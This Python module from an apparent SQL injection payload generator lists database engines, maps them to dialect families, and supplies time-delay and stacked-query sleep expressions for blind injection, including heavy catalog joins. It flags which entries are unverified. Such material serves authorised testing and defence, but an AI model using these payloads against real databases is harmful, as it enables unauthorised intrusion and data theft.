"""DBMS facts: supported list, family mapping, and time/stacked primitives.

Every time-related primitive here was either source-verified this session
(sqlmap payload XML + PayloadsAllTheThings) for the VERIFIED_DBS, or taken from
the original spec as best-effort for the rest. The unverified ones are flagged
at runtime in notes.md rather than presented as confirmed.

Deterministic constants (RND/RSTR) are used instead of random values so output
is reproducible across runs.
"""

# Fixed "random-looking" tokens used inside payloads (kept constant for determinism).
RND = "1337"
RSTR = "injf"

# Order matters: this is the order DBMS families appear for `--db unknown`.
SUPPORTED_DBS = [
    "mysql",
    "mariadb",
    "postgres",
    "redshift",
    "mssql",
    "sybase",
    "oracle",
    "sqlite",
    "db2",
    "firebird",
    "h2",
    "hsqldb",
    "hana",
    "clickhouse",
    "teradata",
    "unknown",
]

# Map each DBMS to the dialect family whose syntax it shares.
_FAMILY = {
    "mysql": "mysql",
    "mariadb": "mysql",
    "postgres": "postgres",
    "redshift": "postgres",   # uses pg_sleep payloads (NOT actually supported on Redshift -> unverified)
    "mssql": "mssql",
    "sybase": "mssql",
    "oracle": "oracle",
    "sqlite": "sqlite",
    "db2": "db2",
    "firebird": "firebird",
    "h2": "h2",
    "hsqldb": "hsqldb",
    "hana": "hana",
    "clickhouse": "clickhouse",
    "teradata": "teradata",
}

# DBMS whose time/boolean forms were source-verified this session.
VERIFIED_DBS = {"mysql", "mariadb", "postgres", "mssql", "sybase", "oracle", "sqlite"}

# Best-effort value-yielding delay expression for non-first-class families.
# Heavy queries delay by forcing huge cartesian products over system catalogs.
GENERIC_TIME_EXPR = {
    "db2": "(SELECT COUNT(*) FROM SYSIBM.SYSTABLES A,SYSIBM.SYSTABLES B,SYSIBM.SYSTABLES C)",
    "firebird": "(SELECT COUNT(*) FROM RDB$FIELDS A,RDB$FIELDS B,RDB$FIELDS C)",
    "teradata": "(SELECT COUNT(*) FROM DBC.TablesV A,DBC.TablesV B,DBC.TablesV C)",
    "clickhouse": "sleep({d})",
    "hana": "(SELECT SLEEP_SECONDS({d}) FROM DUMMY)",
    "h2": "SLEEP({d_ms})",
    "hsqldb": "SLEEP({d_ms})",
}

# Stacked-query delay statement per family (None where the family has no sleep).
_STACKED_DELAY = {
    "mysql": "SELECT SLEEP({d})",
    "postgres": "SELECT PG_SLEEP({d})",
    "mssql": "WAITFOR DELAY '0:0:{d}'",
    "oracle": "BEGIN DBMS_LOCK.SLEEP({d}); END;",
    "sqlite": None,
    "db2": None,
    "firebird": None,
    "teradata": None,
    "clickhouse": "SELECT sleep({d})",
    "hana": "SELECT SLEEP_SECONDS({d}) FROM DUMMY",
    "h2": "CALL SLEEP({d_ms})",
    "hsqldb": "CALL SLEEP({d_ms})",
}


def family(db: str) -> str:
    return _FAMILY[db]


def stacked_delay_template(db: str):
    return _STACKED_DELAY[family(db)]


def is_verified(db: str) -> bool:
    return db in VERIFIED_DBS
